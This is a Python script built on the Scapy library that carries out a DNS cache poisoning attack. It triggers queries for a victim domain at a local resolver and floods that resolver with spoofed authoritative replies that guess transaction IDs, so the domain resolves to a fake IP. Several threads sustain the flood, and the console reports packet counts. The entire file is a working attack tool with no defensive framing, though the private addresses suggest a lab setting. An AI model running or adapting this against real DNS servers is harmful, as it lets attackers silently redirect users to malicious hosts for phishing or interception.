from scapy.all import *
import threading
import time
import random

victim_domain = "example.com"
fake_ip = "192.168.5.80"  
authoritative_ip = "39.107.126.48"  
localdns_ip = "192.168.3.53"

authoritative_port = 53  
localdns_port = 10001 

attack_count = 0

def create_dns_response(txid):
    fake_rr = DNSRR(rrname=victim_domain, type='A', ttl=600, rdata=fake_ip)
    
    dns_layer = DNS(
        id=txid,           
        qr=1,             
        aa=1,            
        rd=0,
        ra=0,
        qd=DNSQR(qname=victim_domain),  
        ancount=1,         
        an=fake_rr         
    )
    
    packet = IP(src=authoritative_ip, dst=localdns_ip) / \
             UDP(sport=authoritative_port, dport=localdns_port) / \
             dns_layer
    
    return packet

def trigger_and_attack():
    global attack_count
    
    while True:
        trigger_packet = IP(dst=localdns_ip)/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname=victim_domain))
        send(trigger_packet, verbose=0)
        
        start_time = time.time()
        packets_sent = 0
        
        while time.time() - start_time < 0.1:  
            for _ in range(50):
                txid = random.randint(0, 65535)
                packet = create_dns_response(txid)
                send(packet, verbose=0)
                attack_count += 1
                packets_sent += 1
        
        time.sleep(0.5)  

def continuous_attack():
    global attack_count
    while True:
        txid = random.randint(0, 65535)
        packet = create_dns_response(txid)
        send(packet, verbose=0)
        attack_count += 1

def dns_poison_attack():
    print("=" * 50)
    print("Starting DNS Poisoning Attack...")
    print(f"Target domain: {victim_domain}")
    print(f"Fake IP: {fake_ip}")
    print(f"Authoritative IP: {authoritative_ip}")
    print(f"Target DNS: {localdns_ip}:{localdns_port}")
    print("=" * 50)

    for i in range(3):
        thread = threading.Thread(target=trigger_and_attack)
        thread.daemon = True
        thread.start()
        print(f"Started trigger thread {i+1}")

    for i in range(5):
        thread = threading.Thread(target=continuous_attack)
        thread.daemon = True
        thread.start()
        print(f"Started continuous thread {i+1}")
    
    print("All threads started, attacking...")
    
    try:
        last_count = 0
        while True:
            time.sleep(5)
            current_count = attack_count
            speed = (current_count - last_count) / 5
            last_count = current_count
            print(f"Total packets: {attack_count}, Speed: {speed:.1f} pkt/s")
    except KeyboardInterrupt:
        print(f"\nAttack ended, total packets: {attack_count}")

if __name__ == "__main__":
    dns_poison_attack()
